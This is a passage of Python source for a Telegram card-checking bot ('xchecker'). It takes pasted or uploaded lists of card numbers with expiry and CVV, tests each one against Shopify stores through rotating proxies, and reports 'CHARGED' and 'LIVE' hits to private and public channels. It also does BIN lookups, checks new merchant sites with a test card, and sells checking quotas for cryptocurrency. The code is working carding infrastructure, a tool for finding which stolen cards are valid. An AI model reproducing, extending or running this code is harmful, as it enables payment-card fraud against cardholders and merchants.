    notify = get_setting("notify_channel", "") or "—"
    tc = get_setting("test_card", "") or "—"
    tp = get_setting("test_proxy", "") or "—"
    return (
        f"{pe('shield')} <b>Admin Panel</b>\n{divider()}\n"
        f"{pe('bolt')} <b>Status</b> · {'🔒 Locked' if get_setting('bot_locked','0')=='1' else '🟢 Active'}\n"
        f"{pe('warn')} <b>Maintenance</b> · {'ON' if get_setting('maintenance','0')=='1' else 'OFF'}\n"
        f"{pe('globe')} <b>Sites</b> · {len(get_sites())} live · {pending_review} for review\n"
        f"{pe('globe')} <b>Endpoints</b> · {len(eps)}\n"
        f"{pe('send')} <b>Force Join</b> · {fj_count} channel(s)\n"
        f"{pe('box')} <b>Hit Log</b> · <code>{esc(str(hit)[:30])}</code>\n"
        f"{pe('send')} <b>Feedback</b> · <code>{esc(str(fb)[:30])}</code>\n"
        f"{pe('bell')} <b>Notify</b> · <code>{esc(str(notify)[:30])}</code>\n"
        f"{pe('card')} <b>Test Card</b> · <code>{esc(str(tc)[:30])}</code>\n"
        f"{pe('globe')} <b>Test Proxy</b> · <code>{esc(str(tp)[:30])}</code>\n"
        f"{divider()}\n{pe('user')} {DEV_TAG}"
    )

async def check_force_sub(uid: int) -> bool:
    if is_admin(uid): return True
    with db() as c:
        chat_ids = [int(r["chat_id"]) for r in c.execute(
            "SELECT chat_id FROM force_channels WHERE enabled=1").fetchall()]
    if not chat_ids: return True
    for cid in chat_ids:
        try:
            m = await bot.get_chat_member(cid, uid)
            if m.status in ("left", "kicked"): return False
        except Exception: pass
    return True

async def notify_site_review(site: str, res: Dict[str, Any], token: str):
    raw_s = ""
    try: raw_s = json.dumps(res.get("raw", {}) or {}, ensure_ascii=False)[:600]
    except: raw_s = str(res.get("raw", ""))[:600]
    text = (
        f"{pe('warn')} <b>Site Review Needed</b>\n"
        f"{divider()}\n"
        f"{pe('globe')} <b>Site</b> · <code>{esc(site)}</code>\n"
        f"{pe('error1')} <b>Class</b> · <code>{esc(res.get('cls',''))}</code>\n"
        f"{pe('check')} <b>Response</b> · {esc(str(res.get('response',''))[:200])}\n"
        f"{divider()}\n"
        f"<b>Raw:</b>\n<code>{esc(raw_s)}</code>"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        pbtn("✓ Keep", icon="check", color="success", callback_data=f"site_keep:{token}"),
        pbtn("✗ Delete", icon="cross", color="danger", callback_data=f"site_del:{token}"),
    ]])
    with db() as c:
        targets = set([OWNER_ID] + [r["uid"] for r in c.execute("SELECT uid FROM admins").fetchall()])
    for tid in targets:
        try: await bot.send_message(tid, text, reply_markup=kb)
        except Exception as e: log.debug(f"site review notify {tid}: {e}")

async def notify_hit(uid: int, username: str, cc: str, res: Dict[str, Any]):
    cls = res.get("cls", "")
    if not is_hit(cls): return
    bin_info = await lookup_bin(cc.split("|")[0][:6])
    hit_card = fmt_hit_card(cc, res, bin_info, username or str(uid))
    hl = get_setting("hit_log_channel", "")
    if hl:
        try:
            cid = int(hl) if str(hl).lstrip("-").isdigit() else hl
            await bot.send_message(cid, hit_card[:4000])
        except Exception as e: log.warning(f"hitlog: {e}")
    pub = get_setting("notify_channel", "")
    if pub:
        kind = "CHARGED" if cls == "charged" else "LIVE"
        amt = float(res.get("amount", 0) or 0)
        txt = (
            f"{pe('approve1')} <b>{kind} HIT</b>\n{divider()}\n"
            f"{pe('user')} <b>user</b> · {esc(username or str(uid))}\n"
            f"{pe('gem')} <b>amount</b> · <b>{amt:.2f} {esc(res.get('currency','USD'))}</b>\n"
            f"{pe('bolt')} <b>gate</b> · {esc(res.get('gateway','Shopify'))}\n"
            f"{pe('clock')} <b>time</b> · {datetime.now().strftime('%H:%M')}\n"
            f"{divider()}\n{pe('user')} {DEV_TAG}"
        )
        try:
            cid = int(pub) if str(pub).lstrip("-").isdigit() else pub
            await bot.send_message(cid, txt)
        except Exception as e: log.warning(f"pub: {e}")

# ══════════════════════════════════════════════════════════════════════════════
#  BACKUP / RESTORE
# ══════════════════════════════════════════════════════════════════════════════
def create_backup_files() -> List[Tuple[str, bytes]]:
    _get_conn().commit()
    os.makedirs(BACKUP_DIR, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    tmp = os.path.join(BACKUP_DIR, f"_tmp_{ts}.db")
    gz  = tmp + ".gz"
    try:
        src = _get_conn()
        dst = sqlite3.connect(tmp)
        src.backup(dst)
        dst.close()
        with open(tmp, "rb") as fi, gzip.open(gz, "wb", compresslevel=6) as fo:
            shutil.copyfileobj(fi, fo)
        with open(gz, "rb") as f:
            data = f.read()
    except Exception as e:
        log.error(f"backup: {e}")
        return []
    finally:
        for p in (tmp, gz):
            if os.path.exists(p):
                try: os.remove(p)
                except: pass
    if len(data) <= BACKUP_SPLIT_BYTES:
        return [(f"xchecker_backup_{ts}.db.gz", data)]
    parts = []
    idx = 0
    for i in range(0, len(data), BACKUP_SPLIT_BYTES):
        idx += 1
        parts.append((f"xchecker_backup_{ts}.part{idx}.db.gz", data[i:i+BACKUP_SPLIT_BYTES]))
    return parts

async def _send_backup_to(chat_id: int):
    files = create_backup_files()
    if not files:
        try: await bot.send_message(chat_id, f"{pe('error1')} <b>Backup failed</b>")
        except: pass
        return
    for fname, data in files:
        try:
            await bot.send_document(
                chat_id, BufferedInputFile(data, filename=fname),
                caption=f"{pe('box')} <b>Backup</b> · <code>{esc(fname)}</code> · {len(data)/1024/1024:.2f} MB")
        except Exception as e:
            log.warning(f"backup send: {e}")
            try: await bot.send_message(chat_id, f"{pe('error1')} Send failed: {esc(str(e)[:120])}")
            except: pass

async def _apply_restore(msg: Message, uid: int, data: bytes, fname: str):
    _restore_buffers.pop(uid, None)
    _pending_state.pop(uid, None)
    try:
        raw = gzip.decompress(data)
    except Exception:
        raw = data
    if not raw.startswith(b"SQLite format 3"):
        return await msg.answer(f"{pe('error1')} <b>Invalid backup · not SQLite</b>")
    global _conn
    with _lock:
        if _conn:
            try: _conn.close()
            except: pass
            _conn = None
    tmp = DB_PATH + ".restore_tmp"
    try:
        with open(tmp, "wb") as f: f.write(raw)
        shutil.move(tmp, DB_PATH)
    except Exception as e:
        return await msg.answer(f"{pe('error1')} <b>Swap failed</b>\n{esc(str(e)[:120])}")
    for ext in ("-wal", "-shm"):
        p = DB_PATH + ext
        if os.path.exists(p):
            try: os.remove(p)
            except: pass
    init_db()
    _rebrand()
    await msg.answer(
        f"{pe('check')} <b>Database Restored</b>\n{divider()}\n"
        f"{pe('box')} <b>File</b> · <code>{esc(fname)}</code>\n"
        f"{pe('diamond')} <b>Size</b> · {len(raw)/1024/1024:.2f} MB")

async def _handle_restore_upload(msg: Message, uid: int, doc):
    fname = (doc.file_name or "backup.db.gz").lower()
    try:
        data = (await bot.download(doc.file_id)).read()
    except Exception as e:
        return await msg.answer(f"{pe('error1')} <b>Download failed</b>\n{esc(str(e)[:120])}")
    m = re.search(r"\.part(\d+)\.", fname)
    buf = _restore_buffers.setdefault(uid, {"parts": {}})
    if m:
        part = int(m.group(1))
        buf["parts"][part] = data
        await msg.answer(
            f"{pe('box')} <b>Part {part} received</b> ({len(data)/1024/1024:.2f} MB)\n"
            f"<blockquote>Upload remaining parts, then send <code>/done_restore</code>.</blockquote>")
        return
    await _apply_restore(msg, uid, data, fname)

async def _daily_backup_loop():
    while True:
        try:
            if get_setting("daily_backup_enabled", "1") != "1":
                await asyncio.sleep(3600); continue
            now = datetime.now(timezone.utc)
            target = now.replace(hour=0, minute=0, second=0, microsecond=0)
            if now >= target:
                target += timedelta(days=1)
            wait = (target - now).total_seconds()
            if wait > 0:
                await asyncio.sleep(wait)
            await _send_backup_to(OWNER_ID)
        except Exception as e:
            log.warning(f"daily backup: {e}")
            await asyncio.sleep(3600)

# ══════════════════════════════════════════════════════════════════════════════
#  SINGLE + MASS CHECK
# ══════════════════════════════════════════════════════════════════════════════
async def do_single(msg: Message, cc: str, uid: int):
    u = get_user(uid)
    username = (u["username"] if u and u["username"] else "") or ""
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Join required channels first</b>", reply_markup=force_join_kb())

    proxies = get_live_proxies(uid)
    if not proxies and not is_admin(uid):
        kb = InlineKeyboardMarkup(
            inline_keyboard=[[pbtn("Add Proxy", icon="plus", color="success", callback_data="proxy_add")]]
        )
        return await msg.answer(
            f"{pe('error1')} <b>Access Denied · Proxy Required</b>\n"
            f"<blockquote>Add a live proxy first using /proxy or the button below.</blockquote>",
            reply_markup=kb,
        )

    if not is_admin(uid):
        now = time.time()
        if now - _last_check_ts.get(uid, 0) < CARD_COOLDOWN_SEC:
            return await msg.answer(f"{pe('clock')} Cooldown {CARD_COOLDOWN_SEC:.1f}s")
        _last_check_ts[uid] = now
        ok, reason = consume_quota(uid, 1)
        if not ok:
            if reason == "banned": return await msg.answer(f"{pe('ban')} <b>You are banned</b>")
            return await msg.answer(f"{pe('error1')} <b>Daily limit reached</b>")

    m = await msg.answer(fmt_loading(cc, SPIN[0]))
    stop = asyncio.Event()

    async def anim():
        i = 0
        while not stop.is_set():
            try: await m.edit_text(fmt_loading(cc, SPIN[i % 4]))
            except Exception: pass
            i += 1
            try: await asyncio.wait_for(stop.wait(), timeout=0.8)
            except asyncio.TimeoutError: pass

    task = asyncio.create_task(anim())
    try:
        proxy = pick_proxy(uid, proxies)
        r = await call_checker(cc, proxy, uid)
    finally:
        stop.set()
        try: await asyncio.wait_for(task, timeout=2)
        except Exception:
            try: task.cancel()
            except Exception: pass

    with db() as c:
        c.execute(
            "INSERT INTO logs(uid,cc,cls,response,amount,currency,gateway,site,ts) VALUES (?,?,?,?,?,?,?,?,?)",
            (uid, cc, r.get("cls", ""), str(r.get("response", ""))[:200],
             float(r.get("amount", 0) or 0), r.get("currency", "USD"),
             r.get("gateway", "Shopify"), r.get("_site", ""), datetime.now(timezone.utc).isoformat()),
        )
        if is_hit(r.get("cls", "")):
            c.execute("UPDATE users SET total_hits=total_hits+1 WHERE uid=?", (uid,))

    await notify_hit(uid, username, cc, r)

    kb = InlineKeyboardMarkup(inline_keyboard=[[
        pbtn("Recheck", icon="rocket", color="primary", callback_data=f"rechk:{cc}"),
        pbtn("Save", icon="star", color="success", callback_data=f"save:{cc}")
    ]])
    text = fmt_single(cc, r)
    try: await m.delete()
    except Exception: pass
    sent = await msg.answer(text, reply_markup=kb)
    if is_hit(r.get("cls", "")):
        mark_keep(msg.chat.id, sent.message_id)

async def do_mass(msg: Message, cards: List[str], uid: int):
    u = get_user(uid)
    username = (u["username"] if u and u["username"] else "") or ""
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Join required channels first</b>", reply_markup=force_join_kb())

    proxies = get_live_proxies(uid)
    if not proxies and not is_admin(uid):
        kb = InlineKeyboardMarkup(
            inline_keyboard=[[pbtn("Add Proxy", icon="plus", color="success", callback_data="proxy_add")]]
        )
        return await msg.answer(
            f"{pe('error1')} <b>Access Denied · Proxy Required</b>\n"
            f"<blockquote>Add a live proxy first using /proxy or the button below.</blockquote>",
            reply_markup=kb,
        )

    if is_admin(uid):
        batch_limit = 10**6
    else:
        plan = get_plans().get(effective_plan(uid), get_plans()["free"])
        batch_limit = plan["batch"]

    skipped = 0
    if not is_admin(uid):
        remaining = quota_remaining(uid)
        if remaining <= 0:
            return await msg.answer(f"{pe('error1')} <b>Daily limit reached</b>")
        if len(cards) > remaining:
            skipped = len(cards) - remaining
            cards = cards[:remaining]
            await msg.answer(
                f"{pe('warn')} <b>Auto-split · daily limit</b>\n"
                f"<blockquote>Processing {len(cards)} / {len(cards)+skipped} cards. "
                f"{skipped} skipped (daily quota).</blockquote>"
            )
        ok, reason = consume_quota(uid, len(cards))
        if not ok:
            if reason == "banned": return await msg.answer(f"{pe('ban')} <b>You are banned</b>")
            return await msg.answer(f"{pe('error1')} <b>Quota error</b>")

    chunks = [cards[i:i+batch_limit] for i in range(0, len(cards), batch_limit)]
    total = len(cards)
    grand_start = time.time()
    cancel = asyncio.Event()
    _mass_tasks[msg.chat.id] = cancel

    pre = await msg.answer(f"{pe('loading')} <b>Preflight · checking proxies…</b>")
    live_proxies, dead_cnt = await preflight_proxies(uid)
    if not live_proxies:
        if is_admin(uid):
            live_proxies = get_live_proxies(uid)
        if not live_proxies:
            try: await pre.delete()
            except: pass
            _mass_tasks.pop(msg.chat.id, None)
            return await msg.answer(f"{pe('error1')} <b>All proxies dead · add fresh ones</b>")
    try: await pre.delete()
    except: pass
    if dead_cnt > 0:
        await msg.answer(f"{pe('warn')} <b>Preflight:</b> {dead_cnt} dead proxies removed · {len(live_proxies)} live")

    if len(chunks) > 1:
        await msg.answer(f"{pe('box')} <b>Split into {len(chunks)} batch(es)</b> · {total} total · {len(live_proxies)} proxies")

    all_results: List[Dict[str, Any]] = []
    total_counts: Dict[str, int] = {}
    all_hits: List[str] = []

    progress_msg = await msg.answer(fmt_progress(0, total, total_counts, 0), reply_markup=kb_cancel())
    last_edit = 0.0
    sem = asyncio.Semaphore(MASS_CONCURRENCY)
    done = 0

    async def one(cc):
        nonlocal done, last_edit
        if cancel.is_set(): return
        async with sem:
            if cancel.is_set(): return
            proxy = pick_proxy(uid, live_proxies)
            r = await call_checker(cc, proxy, uid)
            cls = r.get("cls", "error")
            with db() as c:
                c.execute(
                    "INSERT INTO logs(uid,cc,cls,response,amount,currency,gateway,site,ts) VALUES (?,?,?,?,?,?,?,?,?)",
                    (uid, cc, cls, str(r.get("response", ""))[:200],
                     float(r.get("amount", 0) or 0), r.get("currency", "USD"),
                     r.get("gateway", "Shopify"), r.get("_site", ""), datetime.now(timezone.utc).isoformat()),
                )
            rec = {"cc": cc, **{k: r.get(k) for k in
                    ("cls", "response", "amount", "currency", "gateway", "time_taken",
                     "receipt_url", "_site", "raw")}}
            all_results.append(rec)
            total_counts[cls] = total_counts.get(cls, 0) + 1

            if is_hit(cls):
                all_hits.append(f"{cc} | {cls} | {r.get('response','')[:80]} | "
                                f"{float(r.get('amount',0) or 0):.2f} {r.get('currency','USD')} | {mask_site(r.get('_site',''))}")

            if cls == "charged":
                try:
                    hitmsg = await bot.send_message(uid, fmt_immediate_hit(cc, r))
                    mark_keep(msg.chat.id, hitmsg.message_id)
                except Exception as e: log.warning(f"immediate DM: {e}")

            if is_hit(cls):
                asyncio.create_task(notify_hit(uid, username, cc, r))

            done += 1
            now = time.time()
            if now - last_edit >= MASS_EDIT_INTERVAL:
                last_edit = now
                chunk_info = f"chunk {min((done // batch_limit) + 1, len(chunks))}/{len(chunks)}" if len(chunks) > 1 else None
                try:
                    await progress_msg.edit_text(
                        fmt_progress(done, total, total_counts, now - grand_start, chunk_info),
                        reply_markup=kb_cancel())
                except TelegramBadRequest: pass

    try:
        await asyncio.gather(*(one(c) for c in cards))
    finally:
        _mass_tasks.pop(msg.chat.id, None)
        try: await progress_msg.edit_reply_markup(reply_markup=None)
        except: pass
        elapsed = time.time() - grand_start
        summary = fmt_summary(total, total_counts, elapsed, all_hits, skipped=skipped)
        try:
            s = await progress_msg.edit_text(summary)
            if is_hit("charged") or all_hits:
                mark_keep(msg.chat.id, progress_msg.message_id)
        except: await msg.answer(summary)

        if all_hits:
            content = "\n".join(all_hits).encode()
            await msg.answer_document(
                BufferedInputFile(content, filename="hits.txt"),
                caption=f"{pe('gem')} <b>{len(all_hits)} hit(s)</b>")

        if all_results:
            overview = fmt_session_overview(uid, username, total, total_counts, elapsed, all_results)
            await msg.answer_document(
                BufferedInputFile(overview.encode("utf-8", "ignore"),
                                  filename=f"xchecker_session_{int(time.time())}.txt"),
                caption=f"{pe('box')} <b>Session Overview</b> · {total} cards · {len(all_hits)} hit(s)")

# ══════════════════════════════════════════════════════════════════════════════
#  BULK HELPERS (STRICT SITE VALIDATION)
# ══════════════════════════════════════════════════════════════════════════════
def _extract_site_candidates(raw: str) -> List[str]:
    out = []
    for line in re.split(r"[\r\n,;]+", raw or ""):
        s = line.strip()
        if not s or s.startswith("#"): continue
        s2 = re.sub(r"^https?://", "", s, flags=re.IGNORECASE)
        s2 = s2.split("/")[0].strip()
        if re.match(r"^[A-Za-z0-9.-]+(:[0-9]{1,5})?$", s2) and "." in s2:
            out.append(s)
    return out

def _extract_endpoint_candidates(raw: str) -> List[str]:
    out = []
    for line in re.split(r"[\r\n,;]+", raw or ""):
        s = line.strip()
        if not s or s.startswith("#"): continue
        if "." in s or ":" in s: out.append(s)
    return out

async def _bulk_add_sites(msg: Message, raw: str, uid: int):
    """Strict add: every site is tested with test card. Only good sites are added."""
    sites = [s.strip() for s in re.split(r"[\r\n,;]+", raw) if s.strip() and not s.strip().startswith("#")]
    if not sites:
        return await msg.answer(f"{pe('error1')} No sites found")

    test_card = normalize_cc(get_setting("test_card", DEFAULT_TEST_CARD)) or DEFAULT_TEST_CARD
    test_proxy = get_setting("test_proxy", "")
    if not test_proxy:
        owner_proxies = get_live_proxies(OWNER_ID)
        if owner_proxies:
            test_proxy = random.choice(owner_proxies)

    m = await msg.answer(
        f"{pe('loading')} <b>Validating {len(sites)} site(s)…</b>\n"
        f"<blockquote>{pe('card')} <code>{esc(test_card)}</code>\n"
        f"{pe('globe')} <code>{esc(test_proxy or 'no proxy')}</code></blockquote>")

    added: List[Dict[str, Any]] = []
    exists: List[Dict[str, Any]] = []
    rejected: List[Dict[str, Any]] = []
    sem = asyncio.Semaphore(SITE_CHECK_CONC)
    done = 0
    last_edit = 0.0
    total = len(sites)

    async def one(s):
        nonlocal done, last_edit
        async with sem:
            r = await validate_and_add_site(s, uid, test_card, test_proxy)
        if r["status"] == "added": added.append(r)
        elif r["status"] == "exists": exists.append(r)
        else: rejected.append(r)
        done += 1
        now = time.time()
        if now - last_edit >= 1.5 and done < total:
            last_edit = now
            try:
                await m.edit_text(
                    f"{pe('loading')} <b>Validating sites… {done}/{total}</b>\n"
                    f"<code>{_bar(done * 100 / total)}</code>\n\n"
                    f"{pe('approve2')} Added {len(added)} · "
                    f"{pe('cross')} Rejected {len(rejected)} · "
                    f"{pe('check')} Exists {len(exists)}")
            except TelegramBadRequest: pass

    await asyncio.gather(*(one(s) for s in sites))

    lines = [f"{pe('globe')} <b>Site Validation Complete</b>", divider()]
    if added:
        lines.append(f"{pe('approve2')} <b>Added</b> · {len(added)}")
        for r in added[:10]:
            price_s = f"{r.get('price',0):.2f} {r.get('currency','USD')}" if r.get("price", 0) > 0 else "—"
            lines.append(f"  ✅ <code>{esc(r['url'])}</code> · <b>{price_s}</b>")
    if exists:
        lines.append(f"{pe('check')} <b>Already live</b> · {len(exists)}")
    if rejected:
        lines.append(f"{pe('cross')} <b>Rejected</b> · {len(rejected)}")
        for r in rejected[:10]:
            lines.append(f"  ❌ <code>{esc(r['url'])}</code> · <i>{esc(r.get('reason',''))[:50]}</i>")
    if len(added) + len(rejected) + len(exists) > 20:
        lines.append(f"<i>... and {len(added)+len(rejected)+len(exists)-20} more</i>")
    lines.append(divider())
    lines.append(f"{pe('user')} {DEV_TAG}")
    try: await m.edit_text("\n".join(lines)[:4000])
    except: await msg.answer("\n".join(lines)[:4000])

async def _bulk_del_sites(msg: Message, raw: str, uid: int):
    sites = [s.strip() for s in re.split(r"[\r\n,;]+", raw) if s.strip()]
    if not sites: return await msg.answer(f"{pe('error1')} No sites found")
    deleted = missing = 0
    for s in sites:
        if del_site(s): deleted += 1
        else: missing += 1
    await msg.answer(
        f"{pe('cross')} <b>Sites Deleted</b>\n{divider()}\n"
        f"✅ Deleted: <b>{deleted}</b>\n❌ Not found: <b>{missing}</b>\n{divider()}\n{pe('user')} {DEV_TAG}")

async def _bulk_add_proxies(msg: Message, raw: str, uid: int):
    proxies = parse_proxies(raw)
    if not proxies: return await msg.answer(f"{pe('error1')} No valid proxies")
    m = await msg.answer(f"{pe('loading')} <b>Validating {len(proxies)} proxies...</b>")
    live, dead = await validate_and_save_proxies(uid, proxies)
    await m.edit_text(
        f"{pe('check')} <b>Proxy Validator · Done</b>\n{divider()}\n"
        f"{pe('approve2')} <b>LIVE</b> · {len(live)}\n"
        f"{pe('decline1')} <b>DEAD</b> · {len(dead)}\n{divider()}\n{pe('user')} {DEV_TAG}")

async def _bulk_add_endpoints(msg: Message, raw: str, uid: int):
    items = _extract_endpoint_candidates(raw)
    if not items: return await msg.answer(f"{pe('error1')} No endpoint URLs found")
    added = exists = invalid = 0
    for it in items:
        r = add_endpoint(it, uid)
        if r == "added": added += 1
        elif r == "exists": exists += 1
        else: invalid += 1
    lines = [f"{pe('globe')} <b>Endpoints Added</b>\n{divider()}"]
    if added: lines.append(f"✅ New: <b>{added}</b>")
    if exists: lines.append(f"🔄 Already existed: <b>{exists}</b>")
    if invalid: lines.append(f"❌ Invalid: <b>{invalid}</b>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines))

async def _bulk_del_endpoints(msg: Message, raw: str, uid: int):
    items = _extract_endpoint_candidates(raw)
    if not items: return await msg.answer(f"{pe('error1')} No endpoints given")
    deleted = missing = 0
    for it in items:
        if del_endpoint(it): deleted += 1
        else: missing += 1
    await msg.answer(
        f"{pe('cross')} <b>Endpoints Deleted</b>\n{divider()}\n"
        f"✅ Deleted: <b>{deleted}</b>\n❌ Not found: <b>{missing}</b>\n{divider()}\n{pe('user')} {DEV_TAG}")

async def _process_document(doc, msg: Message, uid: int):
    st = _pending_state.get(uid, {})
    if st.get("type") == "restore" or _restore_buffers.get(uid):
        return await _handle_restore_upload(msg, uid, doc)
    try:
        if doc.file_size and doc.file_size > MAX_DOC_SIZE_MB * 1024 * 1024:
            return await msg.answer(f"{pe('warn')} File too large (max {MAX_DOC_SIZE_MB}MB)")
        buf = await bot.download(doc.file_id)
        raw = buf.read().decode("utf-8", "ignore")
    except Exception as e:
        return await msg.answer(f"{pe('error1')} File error: {esc(e)}")
    fname = (doc.file_name or "").lower()

    if "endpoint" in fname and is_admin(uid): return await _bulk_add_endpoints(msg, raw, uid)
    if "site" in fname and is_admin(uid): return await _bulk_add_sites(msg, raw, uid)
    if "proxy" in fname: return await _bulk_add_proxies(msg, raw, uid)

    cards = parse_cards(raw)
    if cards: return await do_mass(msg, cards, uid)
    if is_admin(uid):
        sc = _extract_site_candidates(raw)
        if sc: return await _bulk_add_sites(msg, raw, uid)
    proxies = parse_proxies(raw)
    if proxies: return await _bulk_add_proxies(msg, raw, uid)
    await msg.answer(f"{pe('error1')} No valid data found (cards/sites/proxies/endpoints)")

# ══════════════════════════════════════════════════════════════════════════════
#  /start FLOW
# ══════════════════════════════════════════════════════════════════════════════
async def _start_flow(msg: Message, uid: int, username: str, full_name: str):
    ensure_user(uid, username or "", full_name or "")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Access Restricted</b>", reply_markup=force_join_kb())
    m = await msg.answer(f"<code>{SPIN[0]} initializing...</code>")
    for i, frame in enumerate(SPIN[1:], start=1):
        await asyncio.sleep(0.5)
        pct = int((i + 1) * 25)
        try: await m.edit_text(f"<code>{frame} loading... {_bar(pct)} {pct}%</code>")
        except: pass
    try: await m.delete()
    except: pass
    frames = fmt_start_frames(uid)
    vid = random.choice(VIDEOS)
    try: sent = await msg.answer_video(video=vid, caption=frames[0])
    except: sent = await msg.answer(frames[0])
    for fr in frames[1:]:
        await asyncio.sleep(0.9)
        try: await sent.edit_caption(caption=fr)
        except: pass
    try: await sent.edit_reply_markup(reply_markup=start_kb(uid))
    except: pass

@router.message(CommandStart())
async def cmd_start(msg: Message):
    uid = msg.from_user.id
    _pending_state.pop(uid, None)
    await _start_flow(msg, uid, msg.from_user.username or "", msg.from_user.full_name or "")

# ══════════════════════════════════════════════════════════════════════════════
#  USER COMMANDS
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("sh"))
async def cmd_sh(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        return await msg.answer("Usage: <code>/sh &lt;cc&gt;</code>")
    cards = parse_cards(arg[1])
    if not cards: return await msg.answer(f"{pe('error1')} Invalid card format")
    if len(cards) == 1: await do_single(msg, cards[0], uid)
    else: await do_mass(msg, cards, uid)

@router.message(Command("msh"))
async def cmd_msh(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        if msg.reply_to_message and msg.reply_to_message.document:
            return await _process_document(msg.reply_to_message.document, msg, uid)
        return await msg.answer("Usage: <code>/msh &lt;list&gt;</code> or upload .txt")
    cards = parse_cards(arg[1])
    if not cards: return await msg.answer(f"{pe('error1')} No valid cards")
    await do_mass(msg, cards, uid)

@router.message(Command("bin"))
async def cmd_bin(msg: Message):
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2 or not re.sub(r"\D", "", arg[1])[:6]:
        return await msg.answer("Usage: <code>/bin &lt;6 digits&gt;</code>")
    b = re.sub(r"\D", "", arg[1])[:6]
    info = await lookup_bin(b)
    if "error" in info: return await msg.answer(f"{pe('error1')} BIN not found")
    await msg.answer(
        f"{pe('gem')} <b>BIN {b}</b>\n{divider()}\n"
        f"{pe('diamond')} <b>Brand</b> · {esc(info.get('brand', 'N/A'))}\n"
        f"{pe('star')} <b>Level</b> · {esc(info.get('level', 'N/A'))}\n"
        f"{pe('check')} <b>Type</b> · {esc(info.get('type', 'N/A'))}\n"
        f"{pe('bank')} <b>Bank</b> · {esc(info.get('bank', 'N/A'))}\n"
        f"{pe('globe')} <b>Country</b> · {info.get('flag', '🌍')} {esc(info.get('country', 'N/A'))}\n"
        f"{divider()}\n{pe('user')} {DEV_TAG}")

@router.message(Command("plans"))
async def cmd_plans(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    await msg.answer(fmt_plans())

@router.message(Command("plan", "profile"))
async def cmd_plan(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    await msg.answer(fmt_profile(msg.from_user.id))

@router.message(Command("buy"))
async def cmd_buy(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    await msg.answer(
        f"{pe('card')} <b>Buy Plans</b>\n{divider()}\n"
        f"{pe('diamond')} Crypto only · USDT / TON\n"
        f"{pe('send')} Contact · {DEV_TAG}\n{divider()}\n"
        f"Use <code>/redeem KEY</code> after purchase.")

@router.message(Command("proxy", "setproxy"))
async def cmd_setproxy(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2 or not arg[1].strip():
        _pending_state[uid] = {"type": "setproxy"}
        return await msg.answer(
            f"{pe('plus')} <b>Send Proxy List</b>\n"
            f"<blockquote>One proxy per line · or upload <code>.txt</code></blockquote>\n"
            f"Use /cancel to abort.")
    await _bulk_add_proxies(msg, arg[1], uid)

@router.message(Command("cancel"))
async def cmd_cancel(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    _restore_buffers.pop(msg.from_user.id, None)
    ev = _mass_tasks.get(msg.chat.id)
    if ev:
        ev.set()
        await msg.answer(f"{pe('cross')} <b>Cancelling...</b>")
    else: await msg.answer("Nothing running")

@router.message(Command("feedback"))
async def cmd_feedback(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/feedback &lt;text&gt;</code>")
    text = arg[1].strip()[:1000]
    fb = get_setting("feedback_group", "")
    if fb:
        try:
            cid = int(fb) if str(fb).lstrip("-").isdigit() else fb
            await bot.send_message(
                cid,
                f"{pe('chat')} <b>Feedback</b>\n{divider()}\n"
                f"{pe('user')} <b>from</b> · {esc(msg.from_user.full_name or 'User')}\n"
                f"{pe('tag')} <b>username</b> · @{esc(msg.from_user.username or 'N/A')}\n"
                f"{pe('box')} <b>id</b> · {uid}\n{divider()}\n"
                f"{esc(text)}\n{divider()}\n{pe('user')} {DEV_TAG}")
        except Exception as e: log.warning(f"feedback: {e}")
    await msg.answer(f"{pe('check')} <b>Feedback sent</b>")

@router.message(Command("redeem"))
async def cmd_redeem(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Join required channels first</b>", reply_markup=force_join_kb())
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/redeem KEY</code>")
    code = arg[1].strip().upper()
    with db() as c:
